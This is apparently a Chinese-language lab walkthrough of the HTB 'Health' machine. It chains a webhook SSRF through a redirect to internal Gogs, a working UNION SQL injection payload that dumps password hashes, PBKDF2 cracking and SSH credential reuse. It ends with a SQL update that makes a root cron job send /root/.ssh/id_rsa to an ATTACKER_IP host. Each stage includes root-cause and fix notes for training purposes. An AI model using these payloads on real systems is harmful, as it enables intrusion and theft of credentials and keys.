# HTB Health — 完整题解

<!-- TTP-WRITEUP:COMMON:BEGIN -->
## 环境、服务与正常业务

Health 是一台 HTB Linux / Medium 机器。玩家可见入口为 HTTP（TCP 80）和 OpenSSH（TCP 22）。Gogs 监听目标本机的 TCP 3000，但该端口不对玩家网络开放。玩家必须从公开的 HTTP Monitoring Tool 业务入口开始，观察服务器实际执行的请求，再判断内部服务是否可达。

本 TryToPwn 版本使用一个 Linux Docker 容器，内部运行 Apache/PHP、Laravel、MariaDB、Gogs、OpenSSH 和 root 计划任务。Gogs 仅绑定 127.0.0.1:3000。目标容器没有第二个靶机容器，也不需要 Worker 编排。

将目标 IP 加入 AttackBox 的 hosts 文件：

~~~text
TARGET_IP health.test
~~~

浏览器访问 http://health.test/。HTTP Monitoring Tool 提供一个 Webhook 表单，字段包括：

- webhookUrl：监控结果发送到的接收地址
- monitoredUrl：服务器需要检查的 URL
- frequency：后台任务的 cron 表达式
- onlyError：是否仅在监控失败时发送通知

Test 会立即执行一次检查，Create 会将任务保存到数据库并显示任务详情，详情页提供 Delete 操作。正常请求、任务持久化、详情展示、删除和直接 Loopback URL 拒绝均由独立 HTTP 客户端验收。

原始 Laravel 应用没有公开完整源代码。这里的 Laravel 代码是依据公开 Writeup、恢复的路由、控制器和数据库结构进行的真实业务重建；不是声称复用了 HTB 私有源码。原题的 Laravel 补丁版本也没有足够证据确定。当前重建使用 PHP 8.3 和 Laravel 13.17+，并在下文明确指出与原题不同的运行时版本。

Gogs 不是仿制服务：镜像运行官方 Gogs v0.5.5 发布包，实际报告版本为 0.5.5.1010 Beta，使用真实 SQLite 数据库。其上游源码、发布版本和 SQL 注入位置均已固定在 SOURCE-LOCK.md。

本题的版本化 Flag 由 labs/health/flags/releases/0.1.0.json 固定。Web Flag 使用 Gogs 原有 user.description 字段作为训练数据；User 与 Root Flag 分别位于真实 Linux 用户文件和 root 文件中。Web Flag 是 TryToPwn 为独立 Web Challenge 增加的训练数据，不属于原始 HTB 镜像内容。
<!-- TTP-WRITEUP:COMMON:END -->

<!-- TTP-WRITEUP:STAGE:BEGIN web-flag -->
## 第一阶段：通过 Webhook 访问内部 Gogs 并取得 Web Flag

### 从正常功能识别服务器端请求

首页的 Test 操作允许用户提交两个 URL：一个作为被监控地址，另一个作为 Webhook 接收地址。正常情况下，应用会读取 monitoredUrl，判断服务是否可用，再把检查结果序列化为 JSON，通过 HTTP POST 发送给 webhookUrl。

这里需要区分两个完全不同的请求方向：

- monitoredUrl 是由目标服务器主动发起的出站请求。
- webhookUrl 是目标服务器向玩家指定接收端发送结果的回调。

当玩家控制了 Webhook 接收端，就可以观察服务器实际取回的内容，而不只是看到一个“检查成功”的提示。

### 利用重定向绕过目标地址校验

应用在接收表单时，会解析提交 URL 的主机名并拒绝若干本地/私有地址范围。这种检查只针对最初提交的 URL。HTTP 检查逻辑使用 PHP file_get_contents()，其 HTTP stream wrapper 默认会跟随重定向。

因此，可以先提交一个允许访问的外部地址。该地址由玩家控制，并返回 HTTP 302，将请求重定向到：

~~~text
http://127.0.0.1:3000/
~~~

浏览器无法直接访问目标的 Loopback 服务，但请求是由目标服务器发起的。关键在于，应用没有在每次重定向后重新验证目标地址，最终请求就到达了只监听本机的 Gogs。

将重定向目标进一步指向 Gogs 的用户搜索 API：

~~~text
http://127.0.0.1:3000/api/v1/users/search?q=...
~~~

Webhook 回调中会包含内部 API 的响应正文。这个过程证明了 SSRF：请求由服务器发起，目标是玩家无法直接连接的内部服务，响应又通过应用自身的 Webhook 功能返回。

### 利用 Gogs 用户搜索 SQL 注入

Gogs 0.5.5 的真实漏洞位于 models/user.go 的 SearchUserByName()。它对关键词做 trim、按第一个空格切分和小写转换后，将用户输入直接拼接进 SQL：

~~~go
opt.Keyword = strings.TrimSpace(opt.Keyword)
opt.Keyword = strings.Split(opt.Keyword, " ")[0]
opt.Keyword = strings.ToLower(opt.Keyword)

err = x.Limit(opt.Limit).
    Where("type=0").
    And("lower_name like '%" + opt.Keyword + "%'").
    Find(&us)
~~~

这不是参数化查询。玩家可以闭合原有的 LIKE 字符串，再通过 UNION ALL SELECT 控制返回行。这里还有一个容易忽略的细节：Gogs 会在第一个普通空格处截断关键词，因此注入内容使用 /**/ 注释分隔 SQL 关键字，不能插入普通空格。

本题的用户表共有 27 列。将第三列（name）构造成 description、密码哈希和盐值的拼接，其余列用占位整数补齐：

~~~sql
')/**/union/**/all/**/select/**/1,2,description||':'||passwd||':'||salt,4,5,6,7,8,9,10,11,12,13,14,15,16,17,18,19,20,21,22,23,24,25,26,27/**/from/**/user--/**/-
~~~

将该表达式放进 Gogs 用户搜索 API 的 q 参数，再通过 SSRF 请求。Gogs API 将 us[i].Name 序列化为 JSON 的 username 字段，因此 UNION 查询控制的第三列会出现在 username 中。玩家可以从 Webhook 收到的 JSON 中解析出：

- description：本题的 Web Flag
- passwd：Gogs 的密码派生值
- salt：该用户的盐值

本阶段 E2E 通过正常 Webhook Test、外部重定向、真实 Gogs API 和 SQL 查询取得 Flag，并将取值与发布版本 Manifest 对照。CI 没有直接读取目标 SQLite 数据库来替代玩家操作。

### 恢复密码并准备下一阶段

Gogs 0.5.5 的 EncodePasswd() 使用 PBKDF2-HMAC-SHA256，迭代次数为 10,000，派生长度为 50 字节。其逻辑等价于：

~~~python
import hashlib

candidate = b"candidate-password"
salt = b"recovered-salt"
derived = hashlib.pbkdf2_hmac("sha256", candidate, salt, 10000, dklen=50)
print(derived.hex())
~~~

将字典候选逐一计算，与提取到的 100 位十六进制值比较，即可验证密码。该密码同时被 Linux SSH 用户 susanne 使用，因此可继续尝试真实 SSH 登录。

### 根因与修复

SSRF 的根因不是“允许某个危险字符串”，而是服务器把一个经过初始校验的 URL 当成了安全目标，却在请求客户端自动跟随重定向后失去了对最终目标的控制。修复时必须在每一跳重定向后重新解析并验证目标，解析 DNS 后校验实际 IP，并拒绝 Loopback、链路本地、私有网段和云元数据地址。更可靠的设计是对目标主机采用明确 allowlist，并限制出站网络访问。

Gogs 的 SQL 注入根因是把用户输入拼接进 SQL。正确修复是使用 ORM 参数绑定，例如 LIKE ?，并将 %keyword% 作为绑定参数；不能依赖空格截断、关键字过滤或 URL 编码来防止注入。
<!-- TTP-WRITEUP:STAGE:END web-flag -->

<!-- TTP-WRITEUP:STAGE:BEGIN user-flag -->
## 第二阶段：使用恢复的凭据取得 SSH User Flag

### 从 Gogs 哈希到 Linux 账户

上一阶段得到的哈希和盐值属于真实 Gogs 用户 susanne。通过 PBKDF2 字典验证恢复密码后，使用 SSH 连接目标：

~~~sh
ssh susanne@TARGET_IP
~~~

输入恢复出的密码。成功后确认当前身份：

~~~sh
id
whoami
~~~

用户应为 susanne。读取其主目录中的 User Flag：

~~~sh
cat /home/susanne/user.txt
~~~

文件由 susanne 所有，权限为 0600。该阶段通过真实 OpenSSH 密码认证和玩家可读的用户文件取得 Flag。独立 E2E 使用 SSH 客户端登录并读取文件，再与当前发布 Manifest 比对。

### 凭据复用为什么有效

Gogs 用户密码与 Linux susanne 账户使用相同的训练密码。Gogs 数据库中的 PBKDF2 派生值本身不是可直接登录的密码；必须先依据正确的算法、迭代次数、盐值和输出长度验证字典候选。恢复后的明文密码被复用到 SSH，才形成从 Web 应用身份数据到操作系统账户的凭据关系。

这也说明为什么不能只看“哈希被提取”就宣称取得了 SSH 访问：哈希提取、离线密码恢复和真实 SSH 登录是三个独立的可验证步骤。

### 根因与修复

最直接的修复是避免跨服务复用密码，特别是不要让代码托管服务账户与 Linux 登录账户共享同一凭据。对 Gogs 账户应采用足够强的唯一密码，并限制 SSH 密码认证、优先使用受控公钥或短期凭据。数据库哈希泄露后，也不应让弱密码字典能够快速恢复登录秘密。
<!-- TTP-WRITEUP:STAGE:END user-flag -->

<!-- TTP-WRITEUP:STAGE:BEGIN root-flag -->
## 第三阶段：篡改监控任务并通过 Root 计划任务取得 Root Flag

### 检查 Web 应用配置与数据库访问

/var/www/health/.env 保存 Laravel 的数据库连接信息。当前文件对普通本地用户可读，因此 susanne 可以读取数据库主机、数据库名、用户名和密码：

~~~sh
cat /var/www/health/.env
~~~

使用其中的凭据连接本机 MariaDB：

~~~sh
mariadb -h 127.0.0.1 -u laravel -p laravel
~~~

数据库中的 tasks 表保存 Webhook 监控任务，包括 UUID、webhookUrl、monitoredUrl、frequency 和 onlyError。玩家可以先在正常 Web 页面创建一条任务，记录其 UUID。这样可以保留正常业务建立的任务记录，再从 SSH 会话中修改对应记录。

### 理解 Root 计划任务的信任边界

Root 每分钟运行 Laravel 的 schedule:run。调度器会读取数据库中的任务记录，再调用 HealthChecker::check()。这个检查函数把 monitoredUrl 交给 PHP file_get_contents()，随后把返回内容通过 cURL POST 到 webhookUrl。

Web 控制器在创建任务时会验证 URL，但 susanne 可以直接修改数据库记录。Root 调度器消费记录时不会重新执行同样的 URL 校验。于是，Web 层的验证并没有保护后续 Root 进程所使用的数据。

将已创建任务修改为本地文件路径，并把 Webhook 指向玩家控制的接收端：

~~~sql
UPDATE tasks
SET monitoredUrl = '/root/.ssh/id_rsa',
    webhookUrl = 'http://ATTACKER_IP:ATTACKER_PORT/root',
    onlyError = 0,
    frequency = '* * * * *'
WHERE id = 'TASK_UUID';
~~~

等待 Root 计划任务运行。Root 进程会读取 /root/.ssh/id_rsa，并将文件内容作为监控结果发送到 Webhook 接收端。这里不是通过 sudo 执行命令，也不是覆盖 Artisan 文件；它利用的是 Root 任务对数据库记录的信任，以及 file_get_contents() 接受本地文件路径的行为。

### 使用 Root SSH 私钥验证权限

从 Webhook 接收端保存返回的私钥，限制本地权限后连接 SSH：

~~~sh
chmod 600 root_id_rsa
ssh -i root_id_rsa root@TARGET_IP
~~~

验证身份并读取 Root Flag：

~~~sh
id
cat /root/root.txt
~~~

本阶段的独立 E2E 先通过 SSH 用户修改真实 MariaDB 任务记录，等待 Root 计划任务将私钥送到独立接收端，再使用该私钥登录真实 OpenSSH Root 账户。测试没有通过 docker exec、挂载目标文件系统或直接读取数据库来取得 Flag。

### 根因与修复

这里存在两个叠加的信任问题：

1. Web 层验证只发生在任务创建时，但低权限用户可以直接修改数据库记录，绕过控制器。
2. Root 计划任务以高权限执行不可信的数据库数据，并将 monitoredUrl 直接交给支持本地文件路径的 PHP 文件读取函数。

修复时，不能只在 Web 表单中增加 URL 黑名单。后台任务应使用独立的低权限服务账户，不应拥有读取 Root 私钥的权限；数据库账号应按最小权限授予，不能让应用用户任意修改后台任务字段；任务执行前必须在可信的服务层重新校验 URL 和协议，并限制为 HTTP/HTTPS。对于 Webhook 目标也应执行出站目标校验，防止结果回传被用于读取或外带敏感文件。

更重要的是，不应让 Root 计划任务直接消费由低权限用户可修改的完整任务记录。可以把用户可配置字段与受信任的执行策略分离，由受限的任务执行器处理。
<!-- TTP-WRITEUP:STAGE:END root-flag -->

## 参考资料与实现边界

- [HTB Health — 原题](https://www.hackthebox.com/machines/health)
- [0xdf — HTB Health](https://0xdf.gitlab.io/2023/01/07/htb-health.html)
- [Gogs v0.5.5 — 官方源码](https://github.com/gogs/gogs/tree/v0.5.5)
- [Gogs v0.5.5 — Linux amd64 官方发布包](https://github.com/gogs/gogs/releases/download/v0.5.5/linux_amd64.zip)
- [Gogs 用户搜索 API](https://github.com/gogs/gogs/blob/v0.5.5/routers/api/v1/users.go)
- [Gogs 用户查询与密码派生](https://github.com/gogs/gogs/blob/v0.5.5/models/user.go)

本 Lab 的正常 Web 应用是根据公开证据重建；Gogs 使用真实受影响版本。TryToPwn 当前运行时使用 Debian 12、PHP 8.3、Laravel 13.17+、MariaDB 10.11、Apache 和 OpenSSH，与原题 Ubuntu 18.04 / MySQL 5.7 等运行时存在差异。漏洞链的关键机制由真实 Gogs SQL 查询、真实 PHP HTTP 重定向行为、真实数据库任务记录和真实 Root 计划任务实现。
